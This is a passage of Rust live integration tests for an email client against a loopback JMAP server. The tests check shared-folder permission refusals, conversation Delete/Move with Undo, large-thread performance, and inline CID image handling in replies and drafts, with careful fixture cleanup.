    let before = [&alice, bob.as_ref()].map(|c| (email_ids(c), mailbox_ids(c), notice_ids(c)));
    let trash = alice.role_ids().unwrap().remove("trash").expect("Alice's existing Trash");
    let share = |id: &str| alice.call(json!([["Mailbox/get",
        {"accountId": alice.account, "ids": [id], "properties": ["shareWith"]}, "share"]]))
        .unwrap()[0][1]["list"][0]["shareWith"][&bob.account].clone();
    let original_trash_share = share(&trash);
    let share_path = format!("shareWith/{}", bob.account);
    let set_grant = |id: &str, rights: Value| -> Result<(), String> {
        let r = alice.call(json!([["Mailbox/set", {"accountId": alice.account, "update": {
            id: {&share_path: rights}
        }}, "share"]]))?;
        if r[0][1]["updated"].get(id).is_some() { Ok(()) }
        else { Err(format!("ACL update: {}", r[0][1]["notUpdated"])) }
    };
    let grant = |id, rights| set_grant(id, rights).unwrap();
    // Only notices for the test folders or the changed grant, and only IDs absent at baseline.
    let created_folders = std::cell::RefCell::new(Vec::<String>::new());
    let cleanup = RestoreShares(|| {
        if let Err(error) = set_grant(&trash, original_trash_share.clone()) {
            eprintln!("Could not restore Alice's test Trash grant: {error}");
        }
        for id in created_folders.borrow().iter().rev() {
            if let Err(error) = alice.delete_mailbox(id) { eprintln!("Could not remove temporary folder {id}: {error}"); }
        }
        if let Err(error) = crate::live_stalwart::refresh(&bob) { eprintln!("Could not refresh Bob's fixture session: {error}"); }
        let mut owned = created_folders.borrow().clone();
        owned.push(trash.clone());
        let notices = match notice_fixtures::list_shares(&bob) {
            Ok(notices) => notices,
            Err(error) => { eprintln!("Could not read test share notices during cleanup: {error}"); return; }
        };
        let ids: Vec<_> = notices.into_iter()
            .filter(|n| n["objectAccountId"] == alice.account && owned.iter().any(|id| n["objectId"] == *id))
            .filter_map(|n| n["id"].as_str().filter(|id| !before[1].2.contains(*id)).map(str::to_owned))
            .collect();
        for calls in notice_fixtures::destroy_calls("ShareNotification", &bob.account, &ids, bob.max_set()) {
            if let Err(error) = bob.request(calls) { eprintln!("Could not remove test share notices: {error}"); }
        }
    });
    let create_folder = |name| {
        let id = alice.create_mailbox(&format!("{tag}-{name}"), None).unwrap();
        created_folders.borrow_mut().push(id.clone());
        id
    };
    let source = create_folder("source");
    let restricted = create_folder("restricted");
    let target = create_folder("target");
    let rights = |add, remove| json!({
        "mayReadItems": true, "mayAddItems": add, "mayRemoveItems": remove,
        "maySetSeen": true, "maySetKeywords": true
    });
    grant(&source, rights(true, true));
    grant(&restricted, rights(true, false));
    grant(&target, rights(true, true));
    if ["mayReadItems", "mayAddItems", "mayRemoveItems"].iter().any(|right| original_trash_share[*right] != true) {
        let mut writable = original_trash_share.clone();
        for right in ["mayReadItems", "mayAddItems", "mayRemoveItems"] { writable[right] = json!(true); }
        grant(&trash, writable);
    }
    let mut fixture = ReviewFixture { client: &alice, ids: vec![] };
    let ids = fixture.create((0..40).map(|i| review_message(&tag, i, true,
        if i == 0 { json!({&source: true, &restricted: true}) } else { json!({&source: true}) },
        true, &format!("2026-11-02T10:{i:02}:00Z"))).collect());
    let snapshot = || alice.get_all("Email/get", &alice.account, &ids.iter().cloned().map(Value::from).collect::<Vec<_>>(),
        Some(&json!(["id", "mailboxIds"]))).unwrap().into_iter()
        .map(|m| (m["id"].as_str().unwrap().to_owned(), m["mailboxIds"].clone())).collect::<HashMap<_, _>>();
    let initial = snapshot();
    let user = bob.login_key();
    unified::set_active(bob.clone());
    let refresh_rights = || {
        crate::live_stalwart::refresh(&bob).unwrap();
        shared_mail::install(bob.state_key(), user.into(), shared_mail::fetch(&bob, false).unwrap());
    };
    refresh_rights();
    let folder = unified::row_id(user, Some(&alice.account), &source);
    let filter = mail::folder_filter(&folder, None);
    let load = || {
        let (page, _) = mail::fetch_list(&bob, filter.clone(), 25, &[], None, true).unwrap();
        assert_eq!(page.total, 1);
        let row = page.emails[0]["id"].as_str().unwrap().to_owned();
        let generation = mail::start_list(filter.clone()).generation;
        mail::list_landed_local(generation, page).unwrap();
        (row, generation)
    };
    let (row, generation) = load();
    let selection = std::slice::from_ref(&row);
    let check = |rows: &[String], action: &str, target: Option<&str>| {
        shared_mail::check_selection(&bob, rows, mail::email, action, false, false, target)
    };
    assert_eq!(mail::action_ids(selection).len(), 32);
    check(&mail::action_ids(selection), "delete", None).expect("only loaded members are writable");
    let scoped = bob.scoped(&alice.account);
    let hydrate = |row: &str, generation| {
        let selection = [row.to_owned()];
        let partial = mail::partial_conversations(&selection).pop().expect("40-message conversation is partial");
        let mut members = scoped.complete_conversation(&partial["__conversationFilter"], partial["threadId"].as_str().unwrap()).unwrap();
        members.retain(|m| m["id"] != unified::real_id(row));
        let key = unified::source_key(user, Some(&alice.account));
        for m in &mut members {
            unified::tag_row(m, user, Some(&alice.account), &key);
            m["__viewMailbox"] = json!(source);
        }
        assert!(mail::complete_conversations(generation, vec![(row.into(), members)]));
        mail::action_ids(&selection)
    };
    let selected = hydrate(&row, generation);
    assert_eq!(selected.len(), 40);
    assert!(check(&selected, "delete", None).unwrap_err().contains("remove mail"));
    assert_eq!(snapshot(), initial, "the refused Delete must leave all 40 messages unchanged");
    eprintln!("PASS shared Delete refused before writing after resolving a restricted sibling outside the 32 loaded messages");

    grant(&restricted, rights(true, true));
    refresh_rights();
    check(&selected, "delete", None).expect("full rights on every membership");
    let run = |rows: &[String], action: &str| {
        let mut p = actions::run_resolved_rows(rows, action, &folder, &row, rows, true).plan;
        mail::apply_remote_record(&scoped, &mut p).unwrap();
        assert!(p.failures.is_empty(), "{:?}", p.failures);
        p.restore_patches.into_iter().collect::<Vec<_>>()
    };
    let undo = run(&selected, "delete");
    assert_eq!(undo.len(), 40);
    assert_eq!(snapshot().len(), 40);
    assert!(snapshot().values().all(|m| *m == json!({&trash: true})));
    shared_mail::check_restore(&scoped, &undo).expect("Delete Undo preflight");
    assert_eq!(scoped.update("Email/set", &alice.account, undo).unwrap(), (40, vec![]));
    assert_eq!(snapshot(), initial, "Undo must restore both of the oldest message's original folders");
    eprintln!("PASS Bob's shared Delete filed all 40 in Alice's Trash only and Undo restored every original folder");

    let (row, generation) = load();
    let selected = hydrate(&row, generation);
    check(&selected, "move", Some(target.as_str())).expect("writable move target");
    let undo = run(&selected, &format!("move:{target}"));
    assert_eq!(undo.len(), 40);
    assert!(undo.iter().all(|(_, p)| p[&jmap::mailbox_path(&source)] == true));
    let moved = snapshot();
    assert_eq!(moved[&ids[0]], json!({&target: true, &restricted: true}));
    grant(&source, rights(false, true));
    refresh_rights();
    assert!(shared_mail::check_restore(&scoped, &undo).unwrap_err().contains("restore mail"));
    assert_eq!(snapshot(), moved, "the refused Undo must leave all 40 messages in place");
    grant(&source, rights(true, true));
    refresh_rights();
    shared_mail::check_restore(&scoped, &undo).expect("restore with rejoin permission restored");
    assert_eq!(scoped.update("Email/set", &alice.account, undo).unwrap(), (40, vec![]));
    assert_eq!(snapshot(), initial);
    eprintln!("PASS shared Move Undo refused before writing without mayAddItems on the original folder, then restored all 40 with that right");

    shared_mail::clear();
    unified::clear();
    drop(fixture);
    drop(cleanup);
    assert_eq!(share(&trash), original_trash_share);
    let after = [&alice, bob.as_ref()].map(|c| (email_ids(c), mailbox_ids(c), notice_ids(c)));
    assert_eq!(after, before);
    eprintln!("PASS fixture counts restored exactly (mail/messages, mailboxes, share notices): Alice {}/{}/{}, Bob {}/{}/{}",
        after[0].0.len(), after[0].1.len(), after[0].2.len(), after[1].0.len(), after[1].1.len(), after[1].2.len());
}

#[test]
#[ignore = "requires the loopback Stalwart alice test account"]
fn live_conversation_round_three() {
    use crate::{mail, thread_rows, ui::actions, unified};
    use std::collections::HashMap;
    use std::sync::Arc;
    use std::time::{Duration, Instant};

    let alice = Arc::new(connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD"));
    let roles = alice.role_ids().unwrap();
    let (inbox, archive, junk, trash) = (&roles["inbox"], &roles["archive"], &roles["junk"], &roles["trash"]);
    let tag = format!("v32roundthree{}", chrono::Utc::now().timestamp_millis());
    let mut fixture = ReviewFixture { client: &alice, ids: vec![] };
    let created = fixture.create((0..48).map(|i| {
        let boxes = match i {
            0 => json!({inbox: true, archive: true}),
            40 => json!({junk: true}),
            _ => json!({inbox: true}),
        };
        let hour = if i > 40 { 11 } else { 10 };
        let time = format!("2026-11-02T{hour}:00:{i:02}Z");
        review_message(&tag, i, i <= 40, boxes, i != 0 && i != 40, &time)
    }).collect());
    let root = &created[0];
    let latest = &created[39];
    let spam = &created[40];
    let read = |ids: &[String]| alice.get_all("Email/get", &alice.account, &ids.iter().cloned().map(Value::from).collect::<Vec<_>>(),
        Some(&json!(["id", "threadId", "mailboxIds", "keywords"]))).unwrap();
    let tid = read(std::slice::from_ref(root))[0]["threadId"].as_str().unwrap().to_string();
    mail::install_mailboxes(&alice.account, &alice.account_scope(), alice.mailboxes().unwrap());
    let server_thread = alice.thread_emails(latest).unwrap();
    let (shown, _, hidden_spam) = mail::conversation_visibility(latest, &server_thread, false);
    assert_eq!(hidden_spam, 1);
    assert!(shown.iter().any(|m| m["id"] == root.as_str() && m["keywords"]["$seen"] != true));
    assert!(!shown.iter().any(|m| m["id"] == spam.as_str()));
    let (revealed, _, _) = mail::conversation_visibility(latest, &server_thread, true);
    assert!(revealed.iter().any(|m| m["id"] == spam.as_str() && m["keywords"]["$seen"] != true));
    eprintln!("PASS the unread Spam reply is hidden until Show");

    let filter = json!({"operator": "AND", "conditions": [
        {"inMailbox": inbox}, {"after": "2026-11-02T09:59:59Z"}, {"before": "2026-11-02T12:00:00Z"}]});
    let (page, section) = mail::fetch_list(&alice, filter.clone(), 1, &[], Some(5), true).unwrap();
    let row = page.emails.iter().find(|m| m["threadId"] == tid).unwrap();
    assert_eq!(page.emails[0]["id"], *latest);
    assert_eq!(row["__unreadSection"], true);
    assert_eq!(row["__threadPartial"], true);
    assert_eq!(page.threads[&tid], 41);
    assert!(thread_rows::members(row).count() <= thread_rows::HYDRATION_LIMIT);
    assert!(thread_rows::unread(row));
    let total = page.total;
    let generation = mail::start_list(filter.clone()).generation;
    mail::list_loaded(&alice, generation, Ok((page, section))).unwrap().unwrap();
    let hydrate = |row_id: &str, filter: &Value, generation| {
        let mut members = alice.complete_conversation(filter, &tid).unwrap();
        members.retain(|m| m["id"] != unified::real_id(row_id));
        if let Some((login, shared, _)) = unified::parse_row(row_id) {
            let key = unified::source_key(login, shared);
            for m in &mut members { unified::tag_row(m, login, shared, &key); }
        }
        assert!(mail::complete_conversations(generation, vec![(row_id.into(), members)]));
        mail::action_ids(&[row_id.into()])
    };
    let ids = hydrate(latest, &filter, generation);
    assert_eq!(ids.len(), 40);
    let mut deleted = actions::run_resolved_rows(&ids, "delete", inbox, latest, &ids, true);
    assert_eq!(mail::list_counts().0, total - 1);
    mail::apply_remote_record(&alice, &mut deleted.plan).unwrap();
    assert!(deleted.plan.failures.is_empty(), "{:?}", deleted.plan.failures);
    assert_eq!(deleted.plan.restore_patches[root], json!({
        jmap::mailbox_path(trash): null, jmap::mailbox_path(inbox): true, jmap::mailbox_path(archive): true
    }));
    assert!(read(&ids).iter().all(|m| m["mailboxIds"] == json!({trash: true})));
    assert_eq!(alice.update("Email/set", &alice.account, deleted.plan.restore_patches.into_iter().collect()).unwrap().0, 40);
    assert_eq!(read(std::slice::from_ref(root))[0]["mailboxIds"], json!({inbox: true, archive: true}));
    eprintln!("PASS old unread lead promoted in a 40-message Inbox row, Delete moved all 40 and Undo restored Inbox+Archive");

    let archive_filter = json!({"inMailbox": archive});
    let page = alice.list_page(archive_filter.clone(), 0, None, 200, true).unwrap();
    let generation = mail::start_list(archive_filter).generation;
    mail::list_landed_local(generation, page).unwrap();
    let mut archived = actions::run_resolved_rows(std::slice::from_ref(root), "archive", archive, root, std::slice::from_ref(root), true);
    mail::apply_remote_record(&alice, &mut archived.plan).unwrap();
    assert!(archived.plan.failures.is_empty(), "{:?}", archived.plan.failures);
    assert_eq!(read(std::slice::from_ref(root))[0]["mailboxIds"], json!({inbox: true, archive: true}));
    eprintln!("PASS Archive in Archive succeeds with both mailbox memberships intact");

    unified::set_active(alice.clone());
    let deadline = Instant::now() + Duration::from_secs(20);
    let (emails, total, threads) = loop {
        let (rows, total, threads) = unified::fetch(Some(tag.clone()), &HashMap::new(), &HashMap::new(), 50, true, unified::View::Inboxes).unwrap();
        if rows.iter().any(|m| unified::real_id(m["id"].as_str().unwrap_or("")) == latest) { break (rows, total, threads); }
        assert!(Instant::now() < deadline, "search index did not show the unified fixture");
        std::thread::sleep(Duration::from_millis(100));
    };
    let representative = emails.iter().find(|m| unified::real_id(m["id"].as_str().unwrap_or("")) == latest).unwrap()["id"].as_str().unwrap().to_string();
    let generation = mail::start_list(json!({"unified": true, "text": tag})).generation;
    mail::list_landed_local(generation, jmap::ListPage { emails, total, threads, ..Default::default() }).unwrap();
    let single = std::slice::from_ref(&representative);
    let removed = actions::run_resolved(single, "delete", mail::CONV, &representative, single);
    mail::apply_remote(&alice, &removed.plan).unwrap();
    let promoted = mail::list_ids().into_iter().find(|id| mail::email(id).is_some_and(|m| m["threadId"] == tid)).unwrap();
    let partial = mail::partial_conversations(std::slice::from_ref(&promoted)).pop().unwrap();
    assert_eq!(partial["__viewMailbox"], *inbox);
    let filter = partial.get("__conversationFilter").unwrap();
    let ids = hydrate(&promoted, filter, generation);
    assert_eq!(ids.len(), 39);
    let mut star = actions::run_resolved_rows(&ids, "star", unified::FOLDER_ID, &promoted, &ids, true);
    mail::apply_remote_record(&alice, &mut star.plan).unwrap();
    assert!(star.plan.failures.is_empty());
    assert!(read(&created[..39]).iter().all(|m| m["keywords"]["$flagged"] == true));
    assert_ne!(read(std::slice::from_ref(latest))[0]["keywords"]["$flagged"], true);
    assert_ne!(read(std::slice::from_ref(spam))[0]["keywords"]["$flagged"], true);
    unified::clear();
    eprintln!("PASS All inboxes retained its source filter after card Delete and Star reached all 39 remaining Inbox members");
}

#[test]
#[ignore = "creates a temporary 10,000-message thread on loopback Stalwart"]
fn live_conversation_action_ten_thousand() {
    use crate::{mail, ui::actions};
    use std::time::Instant;

    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let tag = format!("v32scale{}", chrono::Utc::now().timestamp_millis());
    let folder = alice.create_mailbox(&tag, None).unwrap();
    struct FolderCleanup<'a>(&'a Client, String);
    impl Drop for FolderCleanup<'_> {
        fn drop(&mut self) {
            let result = self.0.delete_mailbox(&self.1);
            eprintln!("Cleaned temporary scale-test folder: {result:?}");
            if !std::thread::panicking() { result.unwrap(); }
        }
    }
    let _folder_cleanup = FolderCleanup(&alice, folder.clone());
    let mut fixture = ReviewFixture { client: &alice, ids: vec![] };
    for start in (0..10_000).step_by(64) {
        fixture.create((start..(start + 64).min(10_000)).map(|i| {
            review_message(&tag, i, true, json!({folder.clone(): true}), true, "2026-11-02T10:00:00Z")
        }).collect());
    }
    mail::install_mailboxes(&alice.account, &alice.account_scope(), alice.mailboxes().unwrap());
    let filter = json!({"inMailbox": folder});
    let page = alice.list_page(filter.clone(), 0, None, 10, true).unwrap();
    assert_eq!((page.total, page.emails.len()), (1, 1));
    let row = &page.emails[0];
    let lead = row["id"].as_str().unwrap().to_string();
    let tid = row["threadId"].as_str().unwrap().to_string();
    assert_eq!(page.threads[&tid], 10_000);
    let generation = mail::start_list(filter.clone()).generation;
    mail::list_landed_local(generation, page).unwrap();
    let worker = Instant::now();
    let mut members = alice.complete_conversation(&filter, &tid).unwrap();
    let lookup_time = worker.elapsed();
    members.retain(|m| m["id"] != lead);
    let ui = Instant::now();
    assert!(mail::complete_conversations(generation, vec![(lead.clone(), members)]));
    let ids = mail::action_ids(std::slice::from_ref(&lead));
    assert!(ids.iter().all(|id| mail::has_email(id)));
    let mut planned = actions::run_resolved_rows(&ids, "delete", &folder, "", &ids, true);
    let ui_time = ui.elapsed();
    assert_eq!(planned.plan.ids.len(), 10_000);
    assert_eq!(mail::list_counts(), (0, 0));
    let remote = Instant::now();
    mail::apply_remote_record(&alice, &mut planned.plan).unwrap();
    let write_time = remote.elapsed();
    assert!(planned.plan.failures.is_empty(), "{} failed: {:?}", planned.plan.failures.len(), planned.plan.failures.first());
    assert_eq!(planned.plan.restore_patches.len(), 10_000);
    eprintln!("PASS 10,000-message Delete: exact membership lookup {lookup_time:?}, list completion/validation/optimistic action {ui_time:?}, server write {write_time:?}");
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_composer_merged_cid_and_missing() {
    use crate::{compose, ui::composer::Composer};

    // Teardown receives only IDs returned when creating a fixture, or a delivery
    // authenticated against the ID and payload of this test's own submission.
    #[derive(Default)]
    struct Created<'a> {
        mail: Vec<(&'a Client, String)>,
        submission: Option<(&'a Client, String)>,
    }
    impl Created<'_> {
        fn clean(&mut self) -> bool {
            let mut ok = true;
            if let Some((client, id)) = self.submission.take() {
                let account = client.account_for("urn:ietf:params:jmap:submission");
                let r = client.call(json!([["EmailSubmission/set", {"accountId": account, "destroy": [id]}, "cleanup"]]));
                ok &= r.is_ok_and(|r| r[0][1]["destroyed"].as_array().is_some_and(|l| l.contains(&json!(id))));
            }
            for (client, id) in self.mail.drain(..).rev() {
                ok &= client.destroy(&[id]).is_ok();
            }
            ok
        }
    }
    impl Drop for Created<'_> {
        fn drop(&mut self) { if !self.clean() { eprintln!("Could not clean every tracked fixture ID"); } }
    }

    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let account_mail = |client: &Client| client.query_all("Email/query", &client.account, json!({})).unwrap();
    let (alice_before, bob_before) = (account_mail(&alice), account_mail(&bob));
    let mut created = Created::default();
    let tag = format!("v34composer{}", chrono::Utc::now().timestamp_millis());
    let cid = format!("{tag}@barbican.test");
    let mut png = std::io::Cursor::new(Vec::new());
    image::RgbaImage::from_pixel(3, 2, image::Rgba([60, 100, 155, 255]))
        .write_to(&mut png, image::ImageFormat::Png).unwrap();
    let logo = base64::engine::general_purpose::STANDARD.encode(png.get_ref());
    let mime = format!("From: Bob <bob@barbican.test>\r\nTo: Alice <alice@barbican.test>\r\n\
        Subject: {tag} original\r\nMIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=logo\r\n\r\n\
        --logo\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Hello Alice <img src=\"cid:{cid}\"></p>\r\n\
        --logo\r\nContent-Type: image/png\r\nContent-ID: <{cid}>\r\nContent-Disposition: inline; filename=logo.png\r\n\
        Content-Transfer-Encoding: base64\r\n\r\n{logo}\r\n--logo--\r\n");
    let inbox = bob.role_ids().unwrap().remove("inbox").unwrap();
    let blob = bob.upload(mime.into_bytes(), "message/rfc822").unwrap().0;
    let response = bob.call(json!([["Email/import", {"accountId": bob.account, "emails": {
        "source": {"blobId": blob, "mailboxIds": {inbox: true}}
    }}, "source"]])).unwrap();
    let source = response[0][1]["created"]["source"]["id"].as_str().unwrap();
    created.mail.push((&bob, source.into()));
    let (original, _) = crate::msgload::fetch_for_open(&bob, source, false).unwrap();
    let opened = compose::start(compose::ComposeKind::Reply, Some(&original), "alice@barbican.test", &[]);
    compose::not_answering();
    let (attachments, inline) = compose::take_carried();
    assert!(attachments.is_empty() && inline.len() == 1);
    let inline = inline.into_iter().map(|(cid, mut part)| {
        let metadata = json!({"blobId": part.blob_id, "name": part.name, "type": part.mime});
        part.blob_id = crate::reader::carry_blob(&bob, &alice, &alice.account, &metadata).unwrap();
        (cid, part)
    }).collect();
    compose::put_carried(attachments, inline);
    let mut composer = Composer::new("Reply", source, &opened);
    composer.missing = Some("1".into());
    assert!(composer.insert_body_text(&format!("Reply payload {tag}")));
    composer.body_dirty = true;
    composer.track_quote();
    composer.sync_body();
    let mut outgoing = compose::outgoing(&composer.saved_form());
    outgoing.from = "alice@barbican.test".into();
    let saved = alice.save_draft(&outgoing, None, &Default::default()).unwrap();
    created.mail.push((&alice, saved.clone()));

    let (saved_message, _) = crate::msgload::fetch_for_open(&alice, &saved, false).unwrap();
    assert!(compose::composer_draft(&saved_message));
    let opened = compose::start_draft(&saved_message).0;
    let mut composer = Composer::new("Draft", "", &opened);
    composer.missing = compose::missing_mark(&saved_message);
    assert_eq!(composer.missing.as_deref(), Some(compose::MISSING_AGAIN));
    let mut outgoing = compose::outgoing(&composer.saved_form());
    let entry = crate::recovery::Entry::from_outgoing("local", "fixture", "Draft", "", 0, &outgoing);
    assert_eq!(entry.to_outgoing().missing_attachments.as_deref(), Some(compose::MISSING_AGAIN));
    assert_eq!(outgoing.inline.len(), 1);
    assert_eq!(outgoing.inline[0].0, cid);
    assert_eq!(outgoing.replaces_draft.as_deref(), Some(saved.as_str()));
    eprintln!("PASS a cross-account CID reply reopened in Composer and retained the draft-only mark in recovery");

    // Explicitly confirm the missing-attachments warning for this fixture.
    outgoing.missing_attachments = None;
    outgoing.from = "alice@barbican.test".into();
    outgoing.hold_seconds = 3;
    let sub = alice.send_message(&outgoing).unwrap().expect("fixture needs delayed send capability");
    created.submission = Some((&alice, sub.clone()));
    let account = alice.account_for("urn:ietf:params:jmap:submission");
    let response = alice.call(json!([["EmailSubmission/get", {"accountId": account,
        "ids": [sub], "properties": ["emailId"]}, "submission"]])).unwrap();
    let sent_id = response[0][1]["list"][0]["emailId"].as_str().unwrap();
    created.mail.push((&alice, sent_id.into()));
    let sent = alice.email_full(sent_id, false).unwrap();
    let message_id = sent["messageId"].as_array().filter(|ids| !ids.is_empty()).expect("outgoing Message-ID");
    let mut delivered = None;
    for _ in 0..90 {
        let candidates = bob.query_all("Email/query", &bob.account, json!({"filter": {"subject": tag}})).unwrap();
        for id in candidates.iter().filter_map(Value::as_str) {
            let m = bob.email_full(id, false).unwrap();
            if m["messageId"].as_array() == Some(message_id) && m["subject"] == outgoing.subject
                && crate::body_text(&m).1.contains(&format!("Reply payload {tag}")) {
                assert!(!bob_before.contains(&json!(id)));
                created.mail.push((&bob, id.into()));
                delivered = Some(m);
                break;
            }
        }
        if delivered.is_some() { break; }
        std::thread::sleep(std::time::Duration::from_millis(150));
    }
    let delivered = delivered.expect("Bob received the message from this exact submission");
    assert!(compose::missing_mark(&delivered).is_none());
    let part = delivered["attachments"].as_array().unwrap().iter().find(|p| p["cid"] == cid).unwrap();
    assert_eq!(part["type"], "image/png");
    let bytes = bob.download(part["blobId"].as_str().unwrap(), "logo.png", "image/png").unwrap();
    assert_eq!(&bytes, png.get_ref());
    eprintln!("PASS Bob received the original CID and PNG bytes without the private draft header");
    let tracked = created.mail.clone();
    assert!(created.clean());
    let (alice_after, bob_after) = (account_mail(&alice), account_mail(&bob));
    assert!(tracked.iter().all(|(client, id)| {
        let after = if client.username == alice.username { &alice_after } else { &bob_after };
        !after.contains(&json!(id))
    }));
    assert!(alice_before.iter().all(|id| alice_after.contains(id)));
    assert!(bob_before.iter().all(|id| bob_after.contains(id)));
    eprintln!("PASS teardown retained all {} Alice and {} Bob pre-existing messages", alice_before.len(), bob_before.len());
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_composer_recheck() {
    use crate::{compose, ui::composer::Composer};
    use crate::jmap::Outgoing;
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let tag = format!("v33composer{}", chrono::Utc::now().timestamp_millis());
    let mut cleanup = Cleanup { alice: &alice, bob: &bob, tag: &tag, extra: vec![] };
    let mut outgoing = Outgoing {
        from: "alice@barbican.test".into(), to: "bob@barbican.test".into(),
        subject: format!("{tag} rejected"), text: tag.clone(), ..Default::default()
    };
    let draft = alice.save_draft(&outgoing, None, &Default::default()).unwrap();
    let drafts = alice.role_ids().unwrap().remove("drafts").unwrap();
    let draft_ids = || alice.query_all("Email/query", &alice.account, json!({"filter": {"inMailbox": drafts}})).unwrap();
    let before = draft_ids();
    outgoing.replaces_draft = Some(draft.clone());
    outgoing.send_at = Some((chrono::Utc::now() + chrono::Duration::days(8)).timestamp_millis());
    assert_eq!(alice.max_delayed_send(), 7 * 86400, "Stalwart limit is 7 days");
    let error = alice.send_message(&outgoing).unwrap_err();
    assert!(error.contains("later than the server allows"), "{error}");
    let after = draft_ids();
    assert_eq!(before, after, "failed sends must leave exactly the same drafts");
    assert!(after.iter().any(|id| id == &draft));
    assert_eq!(alice.email_body(&draft).unwrap()["subject"], outgoing.subject);
    eprintln!("PASS eight-day rejection left {} drafts and kept the original", after.len());

    // Send the exact subject, using the unique test tag in the body for cleanup.
    let body_tag = format!("{tag}subject");
    for account in [&alice, &bob] {
        let tagged = body_tag.clone();
        cleanup.extra.push(Box::new(move || {
            let ids = account.query_all("Email/query", &account.account, json!({"filter": {"body": tagged}})).unwrap()
                .into_iter().filter_map(|id| {
                    let id = id.as_str()?;
                    let mail = account.email_full(id, false).ok()?;
                    (mail["subject"] == "[Internal] x" && crate::body_text(&mail).1.trim() == tagged)
                        .then(|| id.to_string())
                }).collect::<Vec<_>>();
            if !ids.is_empty() { assert_eq!(account.destroy(&ids).unwrap(), ids.len()); }
        }));
    }
    alice.send_message(&Outgoing {
        subject: "[Internal] x".into(), text: body_tag.clone(), send_at: None, replaces_draft: None,
        ..outgoing.clone()
    }).unwrap();
    let receive = |client: &Client, filter: Value| {
        for _ in 0..80 {
            let ids = client.query_all("Email/query", &client.account, json!({"filter": filter})).unwrap();
            if let Some(id) = ids.first().and_then(Value::as_str) { return client.email_full(id, false).unwrap(); }
            std::thread::sleep(std::time::Duration::from_millis(150));
        }
        panic!("loopback delivery did not arrive");
    };
    let received = receive(&bob, json!({"body": body_tag}));
    assert_eq!(received["subject"], "[Internal] x");
    assert!(crate::classification::Label::from_draft(&received).is_none());
    eprintln!("PASS unlabeled delivery kept [Internal] x exactly");

    // Outlook-style raw MIME with a generic content type and an unhelpful extension.
    let mut png = std::io::Cursor::new(Vec::new());
    image::RgbaImage::from_pixel(3, 2, image::Rgba([51, 110, 166, 255]))
        .write_to(&mut png, image::ImageFormat::Png).unwrap();
    let png = png.into_inner();
    let logo = base64::engine::general_purpose::STANDARD.encode(&png);
    let cid = format!("{tag}@barbican.test");
    let bg = format!("background-{cid}");
    let raw = format!("From: Bob <bob@barbican.test>\r\nTo: Alice <alice@barbican.test>\r\n\
        Subject: {tag} Outlook\r\nMIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=fixture\r\n\r\n\
        --fixture\r\nContent-Type: text/html; charset=utf-8\r\n\r\n\
        <table background=\"cid:{bg}\"><tr><td style=\"background-image:url(cid:{bg})\">See [Inline image 2] in my last mail.\r\n\
        <img src=\"cid:{cid}\"></td></tr></table>\r\n\
        --fixture\r\nContent-Type: application/octet-stream\r\nContent-ID: <{cid}>\r\n\
        Content-Disposition: inline; filename=logo.bin\r\nContent-Transfer-Encoding: base64\r\n\r\n{logo}\r\n\
        --fixture\r\nContent-Type: application/octet-stream\r\nContent-ID: <{bg}>\r\n\
        Content-Disposition: inline; filename=background.bin\r\nContent-Transfer-Encoding: base64\r\n\r\n{logo}\r\n--fixture--\r\n");
    let inbox = alice.role_ids().unwrap().remove("inbox").unwrap();
    let blob = alice.upload(raw.into_bytes(), "message/rfc822").unwrap().0;
    let response = alice.call(json!([["Email/import", {"accountId": alice.account, "emails": {
        "outlook": {"blobId": blob, "mailboxIds": {inbox: true}, "keywords": {}}
    }}, "fixture"]])).unwrap();
    let msg_id = response[0][1]["created"]["outlook"]["id"].as_str().unwrap();
    let (original, _) = crate::msgload::fetch_for_open(&alice, msg_id, false).unwrap();
    assert_eq!(original["__cidImageMime"][&cid], "image/png");
    let opened = compose::start(compose::ComposeKind::Reply, Some(&original), "alice@barbican.test", &[]);
    let mut compose_box = Composer::new("Reply", msg_id, &opened);
    assert!(compose_box.insert_body_text("I can still read [Inline image 2]."));
    compose_box.body_dirty = true;
    compose_box.track_quote();
    compose_box.sync_body();
    let mut reply = compose::outgoing(&compose_box.form());
    reply.from = "alice@barbican.test".into();
    reply.subject = format!("{tag} reply");
    assert_eq!(reply.inline.len(), 2, "the background and img are both CID parts");
    let saved = alice.save_draft(&reply, None, &Default::default()).unwrap();
    let (message, _) = crate::msgload::fetch_for_open(&alice, &saved, false).unwrap();
    assert_eq!(message["__cidImageMime"][&cid], "image/png");
    assert!(compose::composer_draft(&message), "own quoted draft should reopen in composer");
    let (opened, _) = compose::start_draft(&message);
    let mut compose_box = Composer::new("Draft", "", &opened);
    assert!(compose_box.insert_body_text("Reopened. "));
    compose_box.body_dirty = true;
    compose_box.track_quote();
    compose_box.sync_body();
    let mut edited = compose::outgoing(&compose_box.form());
    edited.from = "alice@barbican.test".into();
    alice.send_message(&edited).unwrap();
    let received = receive(&bob, json!({"subject": format!("{tag} reply")}));
    let (html, text) = crate::body_text(&received);
    assert!(html.contains("I can still read [Inline image 2].") && html.contains("See [Inline image 2] in my last mail."));
    assert!(text.contains("[Inline image 2]"));
    assert!(html.contains(&format!("background=\"cid:{bg}\"")) && html.contains(&format!("url(cid:{bg})")));
    for id in [cid, bg] {
        let att = received["attachments"].as_array().unwrap().iter().find(|a| a["cid"] == id).unwrap();
        assert_eq!(att["type"], "application/octet-stream");
        assert_eq!(bob.download(att["blobId"].as_str().unwrap(), "logo.bin", "application/octet-stream").unwrap(), png);
    }
    eprintln!("PASS reopened own reply with octet-stream img and background and delivered both Content-IDs byte-for-byte");
    drop(cleanup);
    assert!(matching(&alice, &tag).is_empty() && matching(&bob, &tag).is_empty());
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_composer_parity() {
    use crate::{classification::Label, compose, tplflow, ui::composer::Composer};
    use crate::jmap::{Attachment, Outgoing};
